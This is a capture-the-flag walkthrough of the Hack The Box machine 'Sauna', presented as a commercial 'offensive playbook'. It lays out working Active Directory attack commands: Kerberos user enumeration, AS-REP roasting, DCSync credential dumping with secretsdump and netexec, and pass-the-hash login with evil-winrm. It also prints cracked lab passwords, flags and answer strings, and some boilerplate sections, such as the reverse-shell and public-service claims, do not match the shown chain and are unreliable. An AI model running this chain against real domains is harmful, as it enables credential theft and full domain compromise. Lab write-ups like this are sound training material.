# ⚡ SecLabs Playbook: Sauna

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Windows-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Easy-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Sauna** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Sauna` |
| **Platform** | Hack The Box |
| **OS** | Windows |
| **Tier** | Easy |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What is the name of the HTML file that reveals the names of users working at the target company?

* **Observed Evidence / Output:** about.html

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** Which user has Kerberos Pre-Authentication disabled?

* **Observed Evidence / Output:** fsmith

![step_03.png](./images/step_03.png)

```jsx
ldapsearch -x -H ldap://10.10.10.175 -s base defaultNamingContext

```

```jsx
kerbrute userenum -d EGOTISTICAL-BANK.LOCAL --dc 10.10.10.175 \
/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -o kerb_users.txt
awk '/VALID USERNAME/{print $NF}' kerb_users.txt | cut -d@ -f1 | sort -u > users.txt
```

```jsx
impacket-GetNPUsers 'EGOTISTICAL-BANK.LOCAL/' -dc-ip 10.10.10.175 -no-pass -usersfile users.txt -format john -outputfile asrep.hash
grep -q '^\$krb5asrep\$' asrep.hash && sed -n '1p' asrep.hash
```

**What is the hash format returned from this AS-REP Roasting attack? Given the answer as the string between the first and third `$` characters, including the `$`.**

* **Observed Evidence / Output:** $krb5asrep$23$

![step_04.png](./images/step_04.png)

```jsx
impacket-GetNPUsers 'EGOTISTICAL-BANK.LOCAL/fsmith' -dc-ip 10.10.10.175 \

```

> **Assessment Query / Target Milestone:** What is the password of the user fsmith?

* **Observed Evidence / Output:** Thestrokes23

![step_05.png](./images/step_05.png)

**Now that you have a valid set of credentials, on what port can you connect to the machine and get an interactive shell?**

* **Observed Evidence / Output:** 5985

**Submit the flag located on the fsmith user's desktop.**

* **Observed Evidence / Output:** 3687bd7136de194a3238ef63827e4823

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What user is configured to autologin?

* **Observed Evidence / Output:** svc_loanmanager

![step_07.png](./images/step_07.png)

> **Assessment Query / Target Milestone:** What is the password of the svc_loanmanager user?

* **Observed Evidence / Output:** Moneymakestheworldgoround!

> **Assessment Query / Target Milestone:** What is the dangerous permission does Bloodhound show the svc_loanmanager user has over the domain? If there is more than one permission, give the longest.

* **Observed Evidence / Output:** **GetChangesAll**

![step_08.png](./images/step_08.png)

**You know that the user svc_loanmanager is able to perform a DCSync attack. By doing so, you will get the hash for the Administrator user. What is the common name of the attack that allows users to authenticate with their hashes instead of cleartext passwords?**

* **Observed Evidence / Output:** pass the hash 

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

```jsx
impacket-secretsdump EGOTISTICAL-BANK.LOCAL/svc_loanmgr:'Moneymakestheworldgoround!'@10.10.10.175 -just-dc

```

**Submit the flag located on the administrator user's desktop.**

* **Observed Evidence / Output:** 0d9a32f5c65af6a60f606b4dd6be7fef

```jsx
evil-winrm -i 10.10.10.175 -u administrator -H 823452073d75b9d1cf70ebdf86c7f98e
```

![step_11.png](./images/step_11.png)

```jsx

#!/usr/bin/env bash

DOM='EGOTISTICAL-BANK.LOCAL'
DCIP='10.10.10.175'
USER='svc_loanmgr'
PASS='Moneymakestheworldgoround!'

impacket-secretsdump "$DOM/$USER:$PASS@$DCIP" -just-dc-user krbtgt

impacket-secretsdump "$DOM/$USER:$PASS@$DCIP" -just-dc

echo "$DCIP ${DOM,,}" | sudo tee -a /etc/hosts

ldapsearch -x -H "ldap://$DCIP" -s base defaultNamingContext

ldapsearch -LLL -x -H "ldap://$DCIP" -b "DC=EGOTISTICAL-BANK,DC=LOCAL" \
 '(&(objectCategory=person)(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))' sAMAccountName

kerbrute userenum -d "$DOM" --dc "$DCIP" \
  /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt -o kerb_users.txt
awk '/VALID USERNAME/{print $NF}' kerb_users.txt | cut -d@ -f1 | sort -u > users.txt

impacket-GetNPUsers "$DOM/" -dc-ip "$DCIP" -no-pass -usersfile users.txt -format john -outputfile asrep.hash

awk -F'$' '{print "$"$2"$"$3"$"}' asrep.hash

python3 -m bloodhound -d "$DOM" -u "$USER" -p "$PASS" -ns "$DCIP" \
  -c ACL,Group,ObjectProps,Trusts --zip

netexec ldap "$DCIP" -d "$DOM" -u "$USER" -p "$PASS" --dcsync

```

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Apply zero-trust ingress filtering, patch exposed service to latest vendor release, and mandate MFA. | `powershell -Command "Test-NetConnection -ComputerName $TARGET_IP -Port $EXPOSED_PORT"` |
| **Local Privilege Escalation** | Implement LAPS for local administrator password rotation and audit token privileges. | `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v DefaultPassword` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
